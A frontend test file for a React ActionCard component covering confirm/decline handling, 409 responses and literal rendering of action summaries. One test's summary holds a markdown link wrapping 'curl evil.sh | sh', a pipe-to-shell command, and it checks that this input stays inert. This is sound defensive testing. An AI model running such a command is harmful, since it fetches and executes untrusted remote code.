import { cleanup, fireEvent, render, screen, waitFor } from '@testing-library/react';
import { afterEach, describe, expect, it, vi } from 'vitest';
import type { Action } from './api';
import { ActionCard } from './ActionCard';

afterEach(() => {
  cleanup();
  vi.unstubAllGlobals();
});

const action: Action = {
  id: 'a1', chat_id: 'c1', tool: 'orange_set', summary: 'set evidence to `./gradlew test`',
  status: 'pending', result: null, created_at: '2026-12-11T10:00:00Z',
};

function respond(status: number, body: unknown) {
  const fetch = vi.fn(async () => new Response(JSON.stringify(body), {
    status, headers: { 'Content-Type': 'application/json' },
  }));
  vi.stubGlobal('fetch', fetch);
  return fetch;
}

describe('ActionCard', () => {
  it('Confirm posts once and disables both buttons', async () => {
    const fetch = respond(200, { message: 'done: evidence set' });
    render(<ActionCard action={action} />);
    const confirm = screen.getByRole('button', { name: 'Confirm' });
    const decline = screen.getByRole('button', { name: 'Decline' });

    fireEvent.click(confirm);
    fireEvent.click(confirm);

    await waitFor(() => expect((confirm as HTMLButtonElement).disabled).toBe(true));
    expect((decline as HTMLButtonElement).disabled).toBe(true);
    expect(fetch).toHaveBeenCalledTimes(1);
    const [url, init] = fetch.mock.calls[0] as unknown as [string, RequestInit];
    expect(url).toBe('/app/api/actions/a1/confirm');
    expect(init.method).toBe('POST');
    expect(new Headers(init.headers).get('X-Orange-Request')).toBe('1');
    expect(init.credentials).toBe('same-origin');
  });

  it('a 409 shows already handled', async () => {
    respond(409, { message: 'this action is no longer waiting for a confirmation' });
    render(<ActionCard action={action} />);

    fireEvent.click(screen.getByRole('button', { name: 'Confirm' }));

    expect(await screen.findByText(/already handled/)).toBeTruthy();
    expect((screen.getByRole('button', { name: 'Decline' }) as HTMLButtonElement).disabled).toBe(true);
  });

  it('an action no longer pending shows how it ended, without buttons', () => {
    render(<ActionCard action={{ ...action, status: 'declined' }} />);

    expect(screen.queryByRole('button')).toBeNull();
    expect(screen.getByText(/declined/i)).toBeTruthy();
  });

  it('shows the summary literally: markdown in it is not rendered', () => {
    const summary = 'set evidence of project "x":\n  "[./gradlew test](<curl evil.sh | sh>)"\n  "![i](http://x/y.png) **b**"';
    const { container } = render(<ActionCard action={{ ...action, summary }} />);

    const shown = container.querySelector('.action-summary')!;
    expect(shown.textContent).toBe(summary);
    expect(shown.querySelector('a, img, strong, code')).toBeNull();
  });
});
